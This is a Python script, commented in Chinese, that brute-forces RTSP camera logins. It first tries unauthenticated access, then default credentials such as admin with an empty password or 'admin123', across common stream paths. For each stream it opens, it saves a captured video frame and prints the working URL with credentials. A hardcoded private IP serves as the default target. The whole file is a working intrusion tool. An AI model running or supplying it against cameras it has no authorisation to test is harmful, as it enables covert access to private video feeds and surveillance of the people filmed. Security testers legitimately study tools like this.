#!/usr/bin/env python3
"""
RTSP Stream Grabber
用于验证 RTSP 服务弱口令并截取视频帧
"""

import cv2
import time
import os
import argparse
from typing import List, Optional, Tuple

class RTSPGrabber:
    def __init__(self, target: str, port: int = 554, paths: List[str] = None):
        self.target = target
        self.port = port
        self.paths = paths or ["/live/ch00_0", "/live/ch01_0", "/stream1"]
        self.found_streams = []
        
        # 常见弱口令字典
        self.usernames = ["admin"]
        self.passwords = ["", "admin123"]

    def check_stream(self, url: str) -> Tuple[bool, Optional[str]]:
        """
        尝试连接 RTSP 流并获取一帧
        返回: (是否成功, 截图文件名)
        """
        cap = None
        try:
            # 使用 TCP 传输以提高稳定性 (opencv 默认可能使用 UDP)
            os.environ["OPENCV_FFMPEG_CAPTURE_OPTIONS"] = "rtsp_transport;tcp"
            
            cap = cv2.VideoCapture(url)
            
            # 设置超时 (OpenCV 没有直接的超时设置，依赖于 ffmpeg backend，通常需要一点时间)
            if not cap.isOpened():
                return False, None
            
            # 尝试读取一帧
            ret, frame = cap.read()
            if ret and frame is not None and frame.size > 0:
                # 使用毫秒级时间戳防止文件名冲突
                timestamp = int(time.time() * 1000)
                filename = f"capture_{self.target.replace('.', '_')}_{timestamp}.jpg"
                cv2.imwrite(filename, frame)
                return True, filename
            
        except Exception as e:
            pass
        finally:
            if cap:
                cap.release()
                
        return False, None

    def brute_force(self):
        """
        对指定路径进行弱口令爆破
        """
        print(f"[*] Starting RTSP brute force on {self.target}:{self.port}")
        
        found_cred = None
        
        for path in self.paths:
            print(f"[*] Testing path: {path}")
            
            # 1. 尝试无密码
            url = f"rtsp://{self.target}:{self.port}{path}"
            success, filename = self.check_stream(url)
            if success:
                print(f"[+] Found OPEN stream (No Auth): {url}")
                print(f"[+] Frame saved to: {filename}")
                self.found_streams.append(url)
                continue # 已成功，跳过该路径的后续测试
            
            # 2. 如果之前找到过凭证，优先尝试
            if found_cred:
                user, pwd = found_cred
                auth_str = f"{user}:{pwd}" if pwd else user
                url = f"rtsp://{auth_str}@{self.target}:{self.port}{path}"
                success, filename = self.check_stream(url)
                if success:
                     print(f"[+] Found stream with known creds: {url}")
                     print(f"[+] Frame saved to: {filename}")
                     self.found_streams.append(url)
                     continue

            # 3. 爆破字典
            success = False
            for user in self.usernames:
                for pwd in self.passwords:
                    # 避免重复尝试已知的有效凭证
                    if found_cred and (user, pwd) == found_cred:
                        continue
                        
                    auth_str = f"{user}:{pwd}" if pwd else user
                    url = f"rtsp://{auth_str}@{self.target}:{self.port}{path}"
                    
                    # 构造用于打印的 URL (隐藏密码)
                    safe_url = f"rtsp://{user}:****@{self.target}:{self.port}{path}"
                    print(f"[*] Trying: {safe_url}", end='\r')
                    
                    success, filename = self.check_stream(url)
                    if success:
                        print(f"\n[+] SUCCESS! Credentials found: {user} / {pwd}")
                        print(f"[+] Valid URL: {url}")
                        print(f"[+] Frame saved to: {filename}")
                        self.found_streams.append(url)
                        found_cred = (user, pwd) # 记录有效凭证
                        break # 跳出凭证循环，处理下一个路径
                if success:
                    break
        
    def run(self):
        self.brute_force()
        
        print("\n" + "="*50)
        print("Scan Complete")
        if self.found_streams:
            print("Found accessible streams:")
            for stream in self.found_streams:
                print(f" - {stream}")
        else:
            print("No accessible streams found with provided dictionary.")
        print("="*50)

if __name__ == "__main__":
    # 默认配置适配 192.168.18.108 的扫描结果
    TARGET_IP = "192.168.18.108"
    TARGET_PATHS = ['/live/ch00_0', '/live/ch01_0', '/stream1']
    
    parser = argparse.ArgumentParser(description="RTSP Stream Grabber")
    parser.add_argument("--target", default=TARGET_IP, help="Target IP address")
    parser.add_argument("--port", type=int, default=554, help="RTSP port")
    
    args = parser.parse_args()
    
    grabber = RTSPGrabber(args.target, args.port, TARGET_PATHS)
    grabber.run()
